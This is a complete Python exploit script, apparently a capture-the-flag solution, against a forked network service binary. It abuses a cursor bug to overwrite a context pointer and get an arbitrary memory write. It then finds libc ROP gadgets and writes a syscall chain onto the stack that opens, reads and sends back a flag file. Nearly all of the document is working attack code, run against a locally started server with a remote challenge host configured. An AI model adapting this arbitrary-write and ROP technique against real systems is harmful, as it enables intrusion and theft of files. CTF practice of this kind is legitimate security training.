#!/usr/bin/env python3
import os
import re
import socket
import struct
import subprocess
import time

HOST = 'chall.blackpinker.com'
PORT = 20785
BIN  = "./prob"
LIBC = "./libc.so.6"
WORKDIR = "."


def p32be(x): return struct.pack('>I', x & 0xffffffff)
def p64(x): return struct.pack('<Q', x & 0xffffffffffffffff)


def pkt(op, data=b''):
    # 16-byte request header: [0]=0x80, [1]=opcode, [8:12]=BE payload length
    return b'\x80' + bytes([op]) + b'\x00\x00' + b'\x00'*4 + p32be(len(data)) + b'\x00'*4 + data


def recvn(s, n, timeout=1.0):
    s.settimeout(timeout)
    out = b''
    while len(out) < n:
        b = s.recv(n - len(out))
        if not b:
            raise EOFError('connection closed')
        out += b
    return out


def cmd(s, op, data=b'', timeout=1.0):
    s.sendall(pkt(op, data))
    h = recvn(s, 16, timeout)
    status = struct.unpack('>I', h[4:8])[0]
    ln = struct.unpack('>I', h[8:12])[0]
    body = recvn(s, ln, timeout) if ln else b''
    return status, body


def connect():
    s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    s.connect((HOST, PORT))
    return s


def set_cursor(s, off):
    cmd(s, 2, struct.pack('>I', off))


def set_data_ptr(s, addr):
    # vuln: opcode 4 writes to ctx+0x20+cursor, so cursor=0x20 overwrites ctx->data_ptr at ctx+0x40
    set_cursor(s, 0x20)
    cmd(s, 4, p64(addr))
    set_cursor(s, 0)


def awrite(s, addr, data):
    set_data_ptr(s, addr)
    cmd(s, 3, data)


def start_local_server():
    subprocess.run(['pkill', '-9', 'prob'], stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
    os.chmod(BIN, 0o755)
    p = subprocess.Popen([BIN], cwd=WORKDIR, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
    time.sleep(0.25)
    return p


def get_child_pid(parent_pid):
    for _ in range(100):
        out = subprocess.check_output(['ps', '-eo', 'pid,ppid,comm'], text=True)
        for line in out.splitlines()[1:]:
            parts = line.split()
            if len(parts) >= 3 and parts[1] == str(parent_pid) and parts[2] == 'prob':
                return int(parts[0])
        time.sleep(0.03)
    raise RuntimeError('child pid not found')


def parse_maps(pid):
    maps = open(f'/proc/{pid}/maps').read().splitlines()
    out = {'anon': []}
    for l in maps:
        a, b = l.split()[0].split('-')
        st, en = int(a, 16), int(b, 16)
        perms = l.split()[1]
        if '[stack]' in l:
            out['stack'] = (st, en)
        elif 'libc.so.6' in l and 'r-xp' in l:
            out['libc_base'] = st - 0x28000
        elif 'rw-p' in perms and '/' not in l and '[' not in l:
            out['anon'].append((st, en, l))
    out['mmap_base'] = sorted(out['anon'], key=lambda x: x[1] - x[0], reverse=True)[0][0]
    return out


def gadget_offsets():
    blob = open(LIBC, 'rb').read()
    # Pick gadgets located inside executable PT_LOAD; offsets below 0x28000 are usually non-executable in glibc.
    def find(pat, start=0x28000):
        off = blob.find(pat, start)
        if off < 0:
            raise RuntimeError(f'gadget not found: {pat.hex()}')
        return off
    return {
        'pop_rdi': find(b'\x5f\xc3'),
        'pop_rsi': find(b'\x5e\xc3'),
        'pop_rdx': find(b'\x5a\xc3'),
        'pop_rax': find(b'\x58\xc3'),
        'syscall': find(b'\x0f\x05\xc3'),
    }


def find_v3_offset(stack_hi, mmap_base):
    fake_magic = 0x41424344
    fake_count = 0x55667788
    fake_ctx = struct.pack('<I', fake_magic) + b'A'*12 + struct.pack('<I', fake_count) + b'B'*(0x58 - 20)

    # Scan only near the top of stack. On the provided binary this finds stack_hi-0x2ec8.
    for off in range(0x2000, 0x5000, 8):
        s = connect()
        try:
            # Each forked child gets a private COW copy of mmap, so seed fake_ctx per attempt.
            set_cursor(s, 0)
            cmd(s, 3, fake_ctx)

            candidate = stack_hi - off
            awrite(s, candidate, p64(mmap_base))
            _, body = cmd(s, 8, timeout=0.2)
            if body == struct.pack('<II', fake_magic, fake_count):
                s.close()
                return candidate
        except Exception:
            pass
        finally:
            try: s.close()
            except Exception: pass
    raise RuntimeError('could not find ctx pointer local on stack')


def main():
    parent = start_local_server()
    try:
        # Create one child so we can read its maps. This is for local proof-of-exploit.
        s0 = connect()
        child = get_child_pid(parent.pid)
        maps = parse_maps(child)
        stack_lo, stack_hi = maps['stack']
        mmap_base = maps['mmap_base']
        libc_base = maps['libc_base']
        s0.close()

        print(f'[+] stack     = {stack_lo:#x}-{stack_hi:#x}')
        print(f'[+] mmap buf  = {mmap_base:#x}')
        print(f'[+] libc base = {libc_base:#x}')

        v3 = find_v3_offset(stack_hi, mmap_base)
        ret_addr = v3 - 0x20  # saved RIP of opcode-3 handler sub_984
        print(f'[+] ctx local = {v3:#x}')
        print(f'[+] ret addr  = {ret_addr:#x}')

        g = gadget_offsets()
        pop_rdi = libc_base + g['pop_rdi']
        pop_rsi = libc_base + g['pop_rsi']
        pop_rdx = libc_base + g['pop_rdx']
        pop_rax = libc_base + g['pop_rax']
        syscall = libc_base + g['syscall']

        buf = mmap_base + 0x800
        path_addr = ret_addr + 0x180
        chain = b''.join(map(p64, [
            pop_rax, 2,              # open("./flag", 0)
            pop_rdi, path_addr,
            pop_rsi, 0,
            syscall,
            pop_rax, 0,              # read(3, mmap+0x800, 0x100)
            pop_rdi, 3,              # open returns fd 3 because listening fd 3 was closed in child
            pop_rsi, buf,
            pop_rdx, 0x100,
            syscall,
            pop_rax, 1,              # write(4, mmap+0x800, 0x100)
            pop_rdi, 4,              # accepted socket fd is normally 4
            pop_rsi, buf,
            pop_rdx, 0x100,
            syscall,
        ]))
        payload = chain.ljust(path_addr - ret_addr, b'\x00') + b'./flag\x00'

        s = connect()
        awrite(s, ret_addr, payload)
        s.settimeout(2.0)
        data = b''
        while True:
            try:
                b = s.recv(4096)
                if not b:
                    break
                data += b
            except socket.timeout:
                break
        print(data.rstrip(b'\x00').decode(errors='replace'))
        s.close()
    finally:
        parent.kill()
        subprocess.run(['pkill', '-9', 'prob'], stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)


if __name__ == '__main__':
    main()